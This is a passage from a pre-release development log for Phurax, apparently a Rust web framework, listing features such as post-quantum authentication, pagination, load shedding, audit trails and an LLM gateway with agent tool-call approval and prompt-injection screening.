# Development log before 0.1.0

Every change made while Phurax was developed towards its first release, with the reasons. Entries
marked as breaking are relative to earlier development versions, which were never released. For
the changes of a release see [CHANGELOG.md](CHANGELOG.md).

### Added

- Post-quantum DPoP proofs: proofs signed with ML-DSA-44, ML-DSA-65 or ML-DSA-87 (RFC 9964, `AKP`
  keys) are verified. `[auth.dpop] post_quantum = "require"` refuses classical proofs; the default
  `"allow"` accepts both. Proofs may have 16 KB (before: 8 KB) and the headers of an HTTP/2 request
  64 KB (before: 16 KB), as over HTTP/3. The crypto inventory lists classical proofs as `EXT` (the
  clients decide) instead of `WAIT`. `DpopConfig` gains the field `post_quantum`.
- Documentation in `docs/`, one page per topic; the README is a short overview that links them.
- Skill recipe `post_quantum.rs`: a REST API with post-quantum TLS, sealed values and tokens; it
  runs in the tests with the configuration it shows.
- Post-quantum access tokens: tokens and ID tokens signed with ML-DSA-44, ML-DSA-65 or ML-DSA-87
  (RFC 9964, `AKP` keys in the JWKS) are verified. `[auth.oidc] post_quantum = "require"`, also per
  `[auth.oidc.issuers.<name>]`, refuses classical signatures; the default `"allow"` accepts both.
  The crypto inventory lists ML-DSA for access tokens, and classical token signatures as `EXT`
  (the identity provider decides) instead of `WAIT`; with `require` at every provider they are gone.
  `phurax_security::OidcConfig` gains the field `post_quantum`.
- `[auth.dpop] replay_store = "auto" | "memory" | "session"`: DPoP proofs are remembered in the
  Redis session store when one is configured (`auto`, the default), so a proof is accepted once
  across all instances. `session` requires the Redis session store; Redis down refuses the proof.
- `cargo-phurax pki trust-ca [--dir pki]` records a CA key created elsewhere; `pki ca` records the
  keys it creates under the user's data directory (`cargo-phurax/pki-ca`).
- `phurax::core::log::{text, untrusted, is_unsafe, Text}`: writes control, bidi and invisible
  characters of untrusted text as `\u{..}` for log fields.
- `phurax::core::audit::{spawn, spawn_blocking, Scope}`: tasks a request starts keep its audit
  scope (client address, request id, forwarding conflict).
- `http.rate_limit.forwarded_header = "x-forwarded-for" | "forwarded"`: with `trusted_proxies`
  set, only the named header gives the client address. Unset, both headers are read as before and
  prod warns at startup.
- LLM agents offered remote MCP servers or A2A agents log a warning once at build: their calls are
  never reviewed by `approve`; wrap one in a local `#[tool]` listed in `approve` to review it.
- Keyset pagination (feature `pagination`): a `PageRequest<K>` parameter reads `cursor` and
  `limit`, `req.page(rows, |r| r.id)` returns `Page<T>`, sent as `{"items": [...], "next": …}`
  with an RFC 8288 `Link: <…>; rel="next"` header (relative, from the path the client called,
  other query parameters kept). Cursors are sealed with AES-256-GCM, bound to the endpoint, the
  caller's subject and tenant and an expiry (`ttl_secs`, 3600); altered, foreign, expired or
  oversized cursors are a `400` with one generic message. `[pagination] default_limit` (20),
  `max_limit` (100, larger limits are lowered), keys `PHURAX_PAGINATION__KEYS__<ID>` with
  `current` for rotation; a random key per run in dev and test, a start error in prod when an
  endpoint takes a `PageRequest` and no key is set. OpenAPI documents `cursor`, `limit` and the
  page schema; the crypto inventory lists the cursor encryption; recipe `pagination.rs` in the
  skill.
- Data classification: `#[derive(Classified)]` with `#[data(personal)]`, `#[data(sensitive)]`,
  `#[data(secret)]` on fields (options `subject`, `encrypted`, `purpose`, `retention`; struct-level
  defaults) generates a `Debug` that prints `[personal]` (…) instead of the values, the metadata
  `T::DATA_FIELDS`, and `x-data-classification` on the OpenAPI properties. The app self-report gets
  a `data` section, and `cargo-phurax data-map [--profile prod] [--format md|json] [--check]`
  writes the data map: classified types with tables, endpoints that receive or return them, LLM
  uses and third parties as recipients; `--check` fails on endpoints that return secret fields
  and warns on stored personal data without retention, unencrypted sensitive fields and LLM uses
  with `personal_data = "allow"`. `RouteInfo` gains `request_types` and `response_type`.
- Load shedding (`[http.load_shedding]`, off by default): `mode = "fixed"` limits requests in flight
  to `max_in_flight`; `mode = "adaptive"` adapts the limit to latency (Gradient2 style) between
  `min_limit` and `max_limit`. Requests over the limit wait up to `queue_ms` (50) for a slot and
  then get `503` with `Retry-After: 1`. Health, metrics, the Dev UI and `exempt` path prefixes are
  never shed. Metrics `http_server_requests_in_flight`, `http_server_concurrency_limit`,
  `http_server_requests_shed_total`; a warning at most once a minute while shedding.
- Idempotent HTTP requests (draft-ietf-httpapi-idempotency-key-header): `#[idempotent]` on a
  `POST`, `PUT`, `PATCH` or `DELETE` endpoint runs a request with an `Idempotency-Key` header once
  and answers retries with the stored response (`Idempotent-Replayed: true`) for `ttl_secs`
  (default 24 hours). Keys are scoped to the caller (subject and tenant, anonymous: client
  address) and the endpoint; the same key with another request gets `422`, a retry while the
  first runs `409`; server errors and cancelled requests release the key.
  `#[idempotent(required)]` refuses requests without the header. `[http.idempotency] store =
  "memory"|"redis"`, `max_response_bytes`, `max_entries`, `max_memory_bytes`. OpenAPI documents
  the header; `#[idempotent]` on a `GET` is a compile error. `phurax::idempotency_key`.
- `cargo-phurax threat-model [--profile prod] [--output FILE] [--format md|json] [--check]`: a
  STRIDE threat model derived from the built application (`threat-model.md` or `.json`):
  elements (anonymous and authenticated clients, service clients, MCP agents, third parties, LLM
  providers, the application, data stores), trust boundaries (internet, data stores, third
  parties, LLM providers, tenants), every entry point with its access rule, rate limit and audit,
  and per threat MITIGATED (the Phurax control and where it comes from), PARTIAL or OPEN (the
  attribute or configuration key to add). `--check` fails on OPEN threats rated high. The
  application's self-report (`PHURAX_PRINT_ROUTES=1`) now carries `features`, `hardening` (the
  effective `[http]`, `[auth]`, `[server.tls]`, `[mcp]` and `[graphql]` settings: switches,
  limits, counts and origins, never secrets) and per route `body`, `inputs` and `validated`
  (`RouteInfo::inputs`, `RouteInfo::validated`).
- Disclosure of AI-generated content: `AiGenerated<T>` responses carry the `AI-Disclosure` header
  of the IETF draft draft-abaris-aicdh (an RFC 9651 dictionary with `mode`, `model`, `provider`,
  `reviewed-by`, `date`). `AiGenerated::from_reply(&reply, body)` takes a gateway `Reply` or an
  `AgentReply` (`machine-generated`, the answering model and provider); `.reviewed_by(…)` makes
  it `ai-originated`; `Disclosure::new(AiMode::…)` for content from elsewhere. Values with
  control characters are left out, so the header cannot be split. OpenAPI documents the header.
  A2A answers carry the header and `metadata["ai-disclosure"]`, AG-UI runs the header and a
  `CUSTOM` event `phurax.ai_disclosure`. `Reply` and `AgentReply` gain `provider` (and
  `AgentReply` `provider_model`).
- Conditional requests (RFC 9110): `200` answers to `GET`/`HEAD` with a body up to
  `[http.etags] max_body_bytes` (1 MiB) get a strong `ETag` (SHA-256 of the body), and a matching
  `If-None-Match` gets `304 Not Modified` without a body (`[http.etags] enabled`, on by default;
  responses that set cookies, streams and errors are left alone). The `IfMatch` endpoint
  parameter guards updates against lost updates: `if_match.check(&etag)?` answers `428
  Precondition Required` without `If-Match` and `412 Precondition Failed` when it is stale, weak
  or malformed (`check_if_present` lets requests without it through). `ETag` (`from_version`,
  `from_bytes`, `of`, `new`) and the `Tagged(etag, value)` response set your own ETags. OpenAPI
  documents `If-Match`, `412` and `428`. New errors `Error::precondition_failed` (412) and
  `Error::precondition_required` (428); gRPC maps them to `FAILED_PRECONDITION`, GraphQL to
  `PRECONDITION_FAILED`.
- `#[api_deprecated(since = "…", sunset = "…", link = "…")]` on endpoints and controllers:
  responses carry `Deprecation` (RFC 9745), `Sunset` (RFC 8594) and `Link; rel="deprecation"`
  (appended); `[http.deprecation] enforce_sunset = true` answers `410 Gone` from the sunset day on
  (default `false`); metric `http_deprecated_requests_total{method, route}` and an `info` log per
  caller, endpoint and day (target `phurax::deprecation`); OpenAPI `deprecated: true` with
  `x-sunset`; dates in `cargo-phurax routes`, and `cargo-phurax verify` warns about sunsets less
  than 30 days away or past. Dates and link are checked at compile time.
- Signed URLs (feature `signed-urls`): `#[signed_url]`, an access rule for `#[get]` endpoints
  reachable only through a time-limited link, and `SignedUrls::sign`/`sign_for` to make one
  (`exp`, `kid`, optional `sub`, `sig`: HMAC-SHA256 over the exact path and the sorted query).
  Keys under `[signed_urls] keys` with `current` and `max_ttl_secs`, rotation by key id, a random
  key per run in dev and test, a startup error in prod without one; `cargo-phurax signed-url-key`.
  Refused links get the same `403` for every reason, logged as `signed_url.refused`; a link with
  a subject becomes the request's principal (`SignedUrlGrant` for the details). `Access::SignedUrl`
  in the Security Dev UI, `cargo-phurax routes` and OpenAPI (`signedUrl` scheme); `#[signed_url]`
  on other verbs, tools, GraphQL fields or RPCs, or with another rule, is a compile error.
- Security events for SIEMs (feature `security-events`): every `phurax::audit` event as an OCSF
  1.3 event (Authentication, Account Change, API Activity) with the client address, to the log
  (`[security_events] sink = "log"`, target `phurax::security_events`) or in batches to a collector
  over HTTPS (`sink = "http"`, `url`, `token` from `PHURAX_SECURITY_EVENTS__TOKEN`, `exclude`,
  `batch_size`, `flush_secs`, `queue`), retried with backoff; metrics
  `security_events_total`, `security_events_dropped_total`, `security_events_failed_total`.
  `401`, `403` and `429` responses nothing else reported are logged as `http.refused` audit
  events, once per client and status a minute. Audit events raised in a request carry
  `client_ip`, and the framework's security events name their `action` (`login`,
  `login.refused`, `logout`, `passkey.*`, `api_key.*`, `csrf.refused`, `websocket.refused`,
  `rate_limit`, `policy.denied`, …).
- `cargo-phurax third-parties [--profile prod] [--check]`: the register of third-party providers
  (CycloneDX 1.6 services) from the configuration: REST clients and token endpoints, LLM providers,
  database, Redis, broker, identity provider, Vault, SMTP, OTLP collector, SIEM collector, webhook targets; host
  and port only, never credentials. `[third_parties."host"]` records provider, criticality,
  contract, exit plan, location and data; `--check` fails on undescribed hosts, critical providers
  without contract or exit plan, and plaintext connections. `phurax::third_parties`.
- `cargo-phurax api-diff --save FILE` / `--base FILE [--check] [--format text|json]`: compares the
  API with a committed snapshot (endpoints with access rules, rate limits and `#[audited]`, MCP
  tools, resources, prompts, GraphQL fields, the OpenAPI document). Security changes come first
  (endpoint made public, roles or permissions added, rate limit or `#[audited]` removed, new
  public endpoint), then breaking ones (endpoint removed, path parameter renamed, new required
  parameter or property, type changed, enum value removed from a request, property removed from a
  response, status or content type changed), tightened and compatible ones. Each has a stable id;
  `--check` fails on security and breaking changes not accepted under `[api_diff.accept]`. The
  application's self-report (`PHURAX_PRINT_ROUTES`) now includes the OpenAPI document (feature
  `openapi`) and the accepted changes.

- `[llm] regulations = ["eu-ai-act"]`: opt-in references to the EU AI Act in `cargo-phurax aibom`
  findings. Without it, findings and docs name practices only, not one jurisdiction's articles.

- Reviewed agent tool calls (human oversight): `#[agent(approve = ["cancel_order"],
  approvers = ["support-lead"])]`. In `[llm.approvals] mode = "auto"` (default) a reviewer model
  (`reviewer`, `policies.<Agent>`) allows or refuses each call at once, from the user's request and
  the call, never tool results; only when it is unsure, and approvers are named, does the run
  pause for a person (`mode = "human"`: always). `AgentReply::pending` says what waits. `Agent::approve` / `Agent::reject` continue it once, by
  someone with an approver role in the caller's tenant who is not the caller; replayed decisions
  get `404`. Paused runs wait in `[llm.approvals] store = "memory" | "redis"`, `ttl_secs`. Audit
  events, metric `llm_agent_approvals_total`, AG-UI `CUSTOM` event `phurax.approval_required`,
  and an `aibom` note for high-risk agents that act without approval.
- `cargo-phurax aibom [--profile prod] [--check]`: the AI register as an AI bill of materials
  (CycloneDX 1.6: models as `machine-learning-model` components, declared uses with risk class and
  owner, agents with their tools, dependencies) plus AI governance review findings; `--check` fails on
  unclassified uses, undeclared calls, high-risk uses without the signed audit trail or caller
  rules, and agents with tools outside a declared use. `Register::to_cyclonedx` and
  `Register::findings` in `phurax_llm::aibom`.
- `Erasure` (feature `encryption`): personal data sealed per data subject under its own key,
  wrapped by the `[encryption]` primary key and stored in `phurax_subject_keys`; `erase(subject)`
  deletes the key, so every copy (replicas, exports, backups) becomes unreadable (crypto-shredding,
  right to erasure). Erasures are logged on `phurax::audit`. The database contract gains
  `SubjectKeyStore`, implemented on all seven backends.
- `tls` feature: the application terminates TLS itself (`[server.tls]`, HTTP/1.1 and HTTP/2) with
  post-quantum key exchange, optional or required client certificates and certificate reload on
  rotation. `[auth.mtls.clients]` maps verified client certificates (by DNS name) to principals, so
  access rules apply to services; a token or API key in the request wins. The verified certificate
  is available as `phurax::tls::PeerCertificate`.
- `cargo-phurax pki ca` and `cargo-phurax pki issue <name>`: an internal CA with ML-DSA-65
  certificates (or ECDSA P-256 with `--classic`) for TLS and mTLS between services; keys are
  written owner-only and never overwritten.
- The crypto inventory lists incoming TLS and the server and client CA certificates by their
  algorithm; ML-DSA certificates count as quantum-safe, classical ones as `FIX`.
- Audit trail (feature `audit-trail`): every `phurax::audit` event is also logged as a
  hash-chained record; the start, checkpoints (every `checkpoint_secs` / `checkpoint_every`) and
  the stop are signed with ML-DSA-65 (FIPS 204). `cargo-phurax audit-trail key <id>` creates the
  key, `cargo-phurax audit-trail verify <logs> --public-key id=…` finds altered, removed, inserted
  or reordered records in exported JSON logs. New crate `phurax-trail` (format and verifier).
- Quantum-readiness gate: `cargo-phurax verify --quantum` and `cargo-phurax cbom --check` fail on
  cryptography a quantum computer breaks that the application could replace now. Each weak CBOM
  asset says what replacing it takes (fix, waiting for a standard, decided by others);
  `[crypto.accept]` keeps one with a recorded reason. The inventory now also lists passkeys, DPoP
  proofs and webhook signatures.

- Field encryption (feature `encryption`): `Encryption::seal(context, &value)` / `open` with
  AES-256-GCM keys or hybrid post-quantum key pairs (ML-KEM-768 + X25519; instances with only the
  public key seal but cannot open), values bound to their context, key rotation (`primary`,
  `reseal`), blind indexes for lookups. `cargo-phurax encryption-key [--hybrid | --index]` creates
  keys; the CBOM lists them.
- Background tasks (feature `tasks`): `#[tasks]` impl blocks with `#[task]` methods;
  `Tasks::enqueue(&mut tx, &arg)` and `enqueue_in(…, delay)` record a task in the outbox, run
  after the commit, retried after errors, panics and `[tasks] timeout_secs`, without holding up
  others. The argument type names the task (checked by the compiler).
- Outbox rows can be delayed (`OutboxRecord::delay_secs`, every database backend).
- GraphQL (feature `graphql`): `#[graphql]` impl blocks with `#[query]` and `#[mutation]`
  methods, each with an access rule (checked on every call, `UNAUTHENTICATED`/`FORBIDDEN` error
  codes). The schema follows the Rust types (`JsonSchema`): objects, input objects, enums, `Long`
  and `JSON` scalars. Depth, complexity and size limits; introspection off in prod; JSON `POST`
  only. Fields appear in `cargo-phurax routes`/`verify` and the Dev UI (`/q/dev/graphql`).
- `[outbox] relay = false`: an instance records outbox rows but leaves sending them to the others.
- Mailer (feature `mailer`): `Mailer::send(&mut tx, Mail)` records a mail in the outbox, sent
  over SMTP after the commit with retries and a stable `Message-ID`; `send_now` sends at once.
  TLS (implicit or STARTTLS, never downgraded) is required outside dev/test; header injection,
  too many recipients and oversized mails are refused. In dev and test without `mailer.host`,
  mails are kept in memory (`TestApp::mails`, `wait_for_mails`, Dev UI page `/q/dev/mail`).
- WebTransport over HTTP/3 (feature `webtransport`, `[server.http3.webtransport]`): a
  `WebTransport` extractor whose sessions carry streams and datagrams; endpoint access rules and
  an origin check decide before a session exists.
- HTTP/3 (QUIC), feature `http3`, `[server.http3]`: the same router over QUIC with TLS 1.3 and
  post-quantum key exchange, announced with `Alt-Svc`; bounded connections, streams and headers;
  address validation under load; no 0-RTT.
- Passkeys (WebAuthn) for browser sessions (`[auth.passkeys]`): register after an identity
  provider login, then log in with the passkey alone. Origin, relying party, user verification,
  one-time challenges bound to the browser, and signature counters are checked.
- CloudEvents for messages (`[messaging.cloudevents]`): binary-mode attributes on published
  messages; consumers take `ce_id` as message id and unwrap structured events. AsyncAPI 3.0
  document at `/q/asyncapi` from `#[incoming]` consumers and `[messaging.asyncapi] sends`.
- gRPC `oneof`: `#[grpc_oneof]` enums used as `#[oneof] field: Option<…>` in `#[grpc_message]`,
  wire-compatible with protoc-generated code, declared in `.proto` files and reflection; colliding
  field numbers fail to compile.
- gRPC: gzip-compressed requests (`grpc-encoding: gzip`, every message limited to
  `http.max_body_bytes` after decompression), and gRPC-Web (`application/grpc-web`) for
  browsers over any HTTP version, with the status as the last frame.
- Post-quantum key exchange for Redis, MongoDB and Kafka: `rediss://` URLs work (TLS) under the
  process TLS policy and trust `[network] ca_certs`; MongoDB's driver runs on aws-lc-rs instead of
  ring and offers X25519MLKEM768 first; Kafka allows only hybrid groups under
  `post_quantum = "require"` (`ssl.curves.list` can then not be set).
- Webhooks (feature `webhooks`, Standard Webhooks): `Webhooks::send` records a signed delivery
  (HMAC `v1` or Ed25519 `v1a`) in the outbox, sent after the commit with retries; a failing
  receiver does not hold up others. `IncomingWebhook` + `Webhooks::verify` check signature,
  timestamp and replay of incoming ones (`[webhooks.incoming.<name>]`).
- The outbox runs with webhooks alone (a database with transactions, no broker needed).
- DPoP (RFC 9449): access tokens bound to the client's key (`cnf.jkt`) are accepted only with a
  valid proof (`Authorization: DPoP`, one `DPoP` header: signature by the bound key, method, URL
  against `[auth.dpop] public_url`, age, replay, token hash); a bound token sent as a bearer
  token is refused. `[auth.dpop] mode = "require"` refuses unbound tokens.
- File uploads (feature `uploads`): an `Uploads` parameter reads `multipart/form-data` as a
  stream; `[http.uploads]` limits files, the request and the number of parts while reading
  (413); types are checked by the bytes against `allowed_types` (415; HTML, SVG and XML only by
  name); `Upload::save` stores under a random name with size and SHA-256 and removes partial
  files. `Error::too_large` (413) and `Error::unsupported_media_type` (415).
- Feature flags: `[flags.<name>]` with `enabled`, `tenants`, `roles`, `permissions` and a stable
  `percent` rollout; `Flags::on` / `Flags::require` (404 when off); `[flags] file` is read again
  when it changes (a broken file keeps the flags as they were). Unknown flags are off.
- Images in chats: `Chat::user_image(text, Image::new(bytes)?)` for models that see (PNG, JPEG,
  GIF, WebP recognised by their bytes, at most 5 MiB). Uses with `personal_data = "block"`
  refuse images, which cannot be checked for personal data.
- PDF and image documents for knowledge: `Document::pdf` extracts the text (`[knowledge]
  max_pdf_bytes`, parsed on a thread of its own with a 16 MiB stack after checks that refuse files
  whose nesting, size or parse work would crash or stall the application);
  `Document::image` is read by a model that sees (`[knowledge] vision_model`), and its text and
  description are indexed, checked for prompt injections like any document.
- Hybrid search for knowledge (`[knowledge] search = "hybrid"`, the default): passages are found
  by meaning and by their words (PostgreSQL full text with a GIN index, `text_search` for
  stemming; BM25 in the memory store), merged by reciprocal rank fusion, under the same tenant
  and reader filters. `search = "vector"` keeps vectors only; `candidates` sets how many each
  method finds. `KnowledgeStore::search_words` (optional for other stores).
- Reranking: `Llm::rerank(Rerank::new(query, texts))` orders texts with a rerank model (`[llm]
  rerank`: Voyage, a self-hosted `POST /rerank` server through `provider = "openai"`, or the mock)
  under every gateway rule; knowledge reranks its candidates when one is configured
  (`[knowledge] rerank`).
- Guards on LLM answers (`[llm] answer_guard = "redact" | "block" | "off"`, default `redact`):
  secrets (private keys, tokens of well-known services, JSON web tokens, connection strings with a
  password, the configured model keys) and personal data the model wrote itself are withheld
  (`[WITHHELD_<KIND>]`) or the answer refused, also while streaming (text that may still become a
  leak waits). Logged by kind, `llm_answer_leaks_total`, audit `leaks` and `outcome = "withheld"`.
- OpenTelemetry GenAI semantic conventions: model calls are client spans `chat <model>` /
  `embeddings <model>` with `gen_ai.*` attributes (provider, models, max tokens, finish reason,
  token and cache counts, `error.type`), agent runs `invoke_agent <Agent>` and tool calls
  `execute_tool <tool>` spans; no prompts, answers or tool arguments in spans. New metrics
  `gen_ai_client_operation_duration_seconds` and `gen_ai_client_token_usage`, exported to
  OpenTelemetry as `gen_ai.client.operation.duration` and `gen_ai.client.token.usage` with the
  convention's buckets.
- LLM batches: `Llm::batch(Vec<Chat>)` answers many chats within a day at half the price (the
  Anthropic Message Batches API; one by one for models without one), each under every gateway
  rule. Budgets count half, with the input reserved when the batch is sent; results are read from
  the model's own API; the batch ends and is counted even if the caller stops waiting.
  `[llm] batch_poll_secs` (default 30). The audit event names the mode (`direct`, `streamed`,
  `batch`) instead of `streamed = true`.
- Prompt caching in the LLM gateway: Anthropic models cache the system prompt with the tools, and
  conversations up to their last turn (`[llm.models.<name>] cache = "5m" | "1h" | "off"`, default
  `"5m"`). Cache use of OpenAI-compatible providers is read too. Tenant budgets count tokens by
  price (cache reads a tenth or half, cache writes a quarter more or double); `Usage` has
  `cache_read_tokens`, `cache_write_tokens` and `counted_tokens`, the audit event and
  `llm_tokens_total` (`kind = "cache_read" | "cache_write"`) too.
- Streamed LLM answers: `Llm::chat_stream` returns a `ChatStream` (pieces of text, then the
  whole `Reply`; `into_sse()` for endpoints) under every gateway rule. Refusals come before the
  stream; personal data is put back even when a placeholder is cut in two; fallback only before
  the first piece; a reader that leaves stops the model and still pays for the tokens used.
  Anthropic and OpenAI-compatible providers stream natively. Agents stream too
  (`AgentEvent::TextDelta`), and AG-UI sends the pieces as they arrive.
- REST client: `Request::send_streamed` hands each chunk of a `2xx` body to a callback, which can
  stop reading.
- MCP elicitation and sampling: a tool that takes `ask: Ask` asks the user for a flat form
  (`ask.user::<T>(…)` → `Elicited::{Accepted, Declined, Cancelled}`) or the client's model
  (`ask.model(prompt, max_tokens)` → `Sampled`) over the call's SSE stream. Only the calling user
  can answer; forms never ask for secrets; sampled text is sanitized; requests time out.
- AG-UI: `[ag_ui] agents = ["OrderAgent"]` streams agent runs to web frontends at
  `POST /ag-ui/<Agent>` as Server-Sent Events (text per turn, tool calls and results, run
  finished or error), for logged-in callers with their rights. Only user and assistant text from
  the client is used. `Agent::chat_streamed` sends the same steps as `AgentEvent`s.
- Agent2Agent (A2A): `[a2a.agents.<Agent>]` publishes an `#[agent]` with an Agent Card (its
  configured description, never its instructions) and JSON-RPC `message/send` for logged-in
  callers, run with their rights. `#[agent(agents = ["billing"])]` and `[a2a_clients.billing]`
  ask remote agents as the tool `billing__ask`; cards pointing elsewhere or reading like prompt
  injections are refused.
- MCP client: `#[agent(mcp = ["tickets"])]` gives an agent the allow-listed tools of another MCP
  server (`[mcp_clients.tickets] client, path, tools, roles, as_user`). Tool definitions that look
  like prompt injections are dropped and the definitions are read once; calls pass the same
  roles, output guard and audit as local tools; `as_user = true` calls as the user through token
  exchange, with an MCP session per user.
- Token exchange (RFC 8693): `[rest_clients.<name>.token_exchange]` and
  `.on_behalf_of(&principal)` call another service as the user, with a token the identity provider
  issues for it, cached per user; `actor = true` names the application as the actor. The caller's
  token (`Principal::access_token`, never serialized or printed) is never forwarded.
- gRPC servers offer the standard health service `grpc.health.v1.Health` (`Check`, `Watch`) with
  the readiness checks of `/q/health/ready`, for Kubernetes gRPC probes; and server reflection
  (`grpc.reflection.v1` and `v1alpha`) for grpcurl and Postman, public in dev and test and off in
  prod (`[grpc] reflection = "off" | "public" | "authenticated"`, `[grpc] health = false`).
  `phurax::grpc::descriptors()` builds the protobuf descriptors of the services.
- Crypto inventory: `cargo-phurax cbom` writes a CycloneDX 1.6 cryptography bill of materials
  (`cbom.cdx.json`) as the built application reports it: TLS key exchange groups and cipher suites
  under `[network] post_quantum`, token signature algorithms, session encryption, API key hashing
  and randomness, each with its purpose and NIST quantum security level. The summary marks what a
  quantum computer breaks. `phurax::crypto::inventory` for your own reports.
- Post-quantum key exchange: TLS connections offer the hybrid X25519MLKEM768 (ML-KEM-768,
  FIPS 203) first. `[network] post_quantum = "require"` accepts only hybrid post-quantum groups on
  HTTP connections (identity provider, Vault, LLM providers, REST clients, OpenTelemetry) and
  Cassandra. PostgreSQL, MySQL and NATS now use the aws-lc-rs TLS backend as well (was `ring`),
  so they offer the hybrid too. `NetworkConfig::install_tls`, `phurax::core::tls_provider`.
- gRPC messages take enums and maps: `#[grpc_enum]` on an enum with numbered variants (one `= 0`,
  which unknown numbers decode as), and `HashMap<K, V>` / `BTreeMap<K, V>` fields with `String`,
  `bool` or integer keys. Messages encode exactly as `protoc`-generated code does, and
  `cargo-phurax proto` writes `enum` and `map<…>` declarations. `FieldKind::Enum` and
  `Label::Map` are new variants in the schema types.
- LLM gateway (feature `llm`, `cargo-phurax add llm`): `Llm` with `chat`, `ask` and `extract`
  (structured output into a `JsonSchema` type) for Anthropic and OpenAI-compatible models under
  `[llm.models.<name>]`. Personal data (e-mail, IBAN, card, phone, IPv4 and own patterns) is
  replaced by placeholders before a request leaves and restored in the answer; tokens are
  budgeted per tenant and day (`[llm.budget]`, in memory or Redis, `429` when used up);
  unavailable or refusing models fall back along `fallback`; every call is audited without its
  text and measured (`llm_*` metrics). API keys are secrets that rotate without a restart;
  outgoing calls follow the REST client's network rules. `provider = "mock"` for dev and test.
- AI governance for the LLM gateway: declared uses under `[llm.purposes.<name>]` (description,
  owner, risk class, allowed models, roles and permissions of callers, `personal_data = "redact" |
  "block" | "allow"`, token cap and budget per tenant). With any use declared, every call names
  one. Kill switches for all calls, single models and single uses, in configuration and at
  runtime (`Llm::set_enabled`, `Llm::set_model_enabled`, audited). `Llm::register()` and the Dev
  UI page `/q/dev/ai` list models and uses with their controls.
- Agents: `#[agent(purpose, tools = [...], model, max_steps)]` on a unit struct whose doc comment
  is the instructions; `agent.run(&principal, text)` lets the model call the named `#[tool]`
  methods until it answers. The model is offered only the tools the caller may use and every
  call is checked again; tool results are redacted, checked for prompt injections
  (`[llm] tool_output_guard`) and capped; every turn goes through the gateway's rules; tool calls
  are audited. Tool calling in the gateway for Anthropic and OpenAI-compatible models and the
  mock (`call:<tool> {json}`). Agents are checked at startup and listed in the AI register.
- Embeddings in the LLM gateway: `Llm::embed(Embed::documents(..) | Embed::query(..))` with the
  model in `[llm] embedding`; providers `voyage`, `openai` and `mock`; the gateway's rules
  (declared uses, callers, budgets, personal data, kill switches, audit), never a fallback.
- Knowledge (feature `knowledge`): `Knowledge::add(Document)` splits, embeds and stores documents
  with their readers (tenant and roles, permissions or public); `search` and `answer` (with
  cited sources) see only what the caller may read, filtered in the store and checked again.
  Documents with prompt-injection phrases are refused. Stores: `memory` and `postgres`
  (pgvector).
- Knowledge on PostgreSQL searches through an HNSW index per vector size (`[knowledge] index =
  "hnsw"`, the default; `"exact"` compares every candidate), with iterative scans so tenant and
  reader filters cannot leave a search short; `ef_search` sets recall against speed. Needs
  pgvector 0.8. Existing tables get the new `dims` column at startup.
- Eval reports compared between runs: `PHURAX_EVAL_BASELINE` points at the reports of an
  earlier run, and each report lists the cases that regressed or were fixed, new and removed
  cases, and the score and tokens before and after; `Report::assert_no_regressions` fails the
  test on a regression. `PHURAX_EVAL_DIR` also writes a Markdown summary per set for pull
  requests, with model text escaped. `Report::load` and `Report::compare` for your own tooling.
- Evaluation (`phurax::llm::eval`): test sets in TOML (`EvalSet::load`) with checks for words,
  regular expressions, tool calls, cited and withheld documents, error statuses and a rubric
  graded by a judge model; `run` scores an agent, knowledge or any call in `cargo test`, and
  `Report::assert_passes` fails the test below `min_score`. Unknown keys and cases without checks
  are refused. Judged answers reach the judge as untrusted data, and answers with
  prompt-injection phrases fail ungraded. `PHURAX_EVAL_DIR` writes a JSON report per set for CI.
- Databases: besides PostgreSQL, the features `mysql` (MySQL 8, MariaDB 10.6+), `sqlite`
  (bundled), `mssql` (SQL Server 2019+, Azure SQL), `oracle` (Oracle Database 19c+, needs the
  Oracle Instant Client), `mongodb` and `cassandra` (Apache Cassandra 4+, ScyllaDB). An
  application enables one; `phurax::db`, `Db`, `Repository<T>` and `#[derive(Entity)]` belong to
  it. Repositories, tenant scoping, migrations at startup, Dev Services, health checks,
  credential rotation, cluster-wide jobs and runtime API keys work on all of them; the
  transactional outbox and idempotent consumers on all but Cassandra (which has no multi-row
  transactions: `#[incoming(…, idempotent)]` does not compile there and says why).
  `cargo-phurax add <database>` replaces another database feature. A conformance test
  (`crates/phurax/tests/db.rs`) runs the same checks against every backend, in CI too.
- `phurax::db::Timestamp`: points in time (a `jiff::Timestamp`) for entity fields and `find`
  parameters on every database, stored in its timestamp type in UTC.
  On SQL Server, entity fields and `find` parameters implement `phurax::db::SqlValue` (common
  types, their references and `Option`s, `Timestamp`); a custom field type implements it instead
  of tiberius' `ToSql`. Oracle sessions run in UTC (set when a session is created), so times
  read and compare the same whatever the machine's time zone.
- `Db::begin()` starts a transaction on every database with transactions.
- `DevService::platform` runs single-architecture images (SQL Server) on other hosts.
- Middleware: `#[middleware]` on `impl Middleware for Type` (a `#[service]`, with injection) runs
  code around endpoints. `#[with(Type)]` applies it to a controller or an endpoint,
  `#[middleware(global, order = N)]` to every endpoint (`[middleware.<Type>] enabled = false`
  turns one off). It runs after the rate limit and the access rule and cannot change the caller's
  principal. `cargo-phurax routes --json` lists it.
- Request ids: every request carries `RequestId`, from a plain `X-Request-Id` of the caller or
  random; it is in the log span (`request.id`) and the `X-Request-Id` response header.
- Enterprise environments ([ENTERPRISE.md](ENTERPRISE.md)):
  - `[network]`: `ca_certs` are trusted by every outgoing HTTP connection (identity provider,
    Vault, OpenTelemetry collector, REST clients); `proxy` and `no_proxy` route the connections
    Phurax opens itself through an egress proxy. REST clients opt in with
    `[rest_clients.<name>] proxy = true` and then reach only their `base_url` and `allowed_hosts`.
  - `[auth.oidc.role_mapping]` maps values of the roles claim (directory group ids) to roles; with
    a mapping only mapped values grant roles.
  - `[auth.oidc.issuers.<name>]` accepts tokens of further identity providers, each with its own
    keys, audience, claims and mapping.
  - `[devservices] registry` pulls every Dev Service image from a registry mirror.
  - `cargo-phurax new --phurax-git <url>` / `--phurax-registry <name>` (defaults from `PHURAX_GIT`
    / `PHURAX_REGISTRY`) take Phurax from an internal mirror or Cargo registry.
- HTTP listener limits (plain and TLS): `[http] max_connections` (10000; more clients wait in the
  kernel backlog), `header_read_timeout_secs` (30, 1 to 3600: request headers, and a connection's
  first request, must arrive by then), `idle_timeout_secs` (300, `0` = off, at most 86400) and
  `max_connections_per_client` (256, `0` = off: open connections of one client address over TCP and
  HTTP/3 together, IPv6 per `http.rate_limit.ipv6_prefix` network; peers in
  `http.rate_limit.trusted_proxies` are exempt). `phurax_web::ConnectionLimits` (fields
  `max_connections`, `max_connections_per_client`, `trusted_proxies`, `ipv6_prefix`,
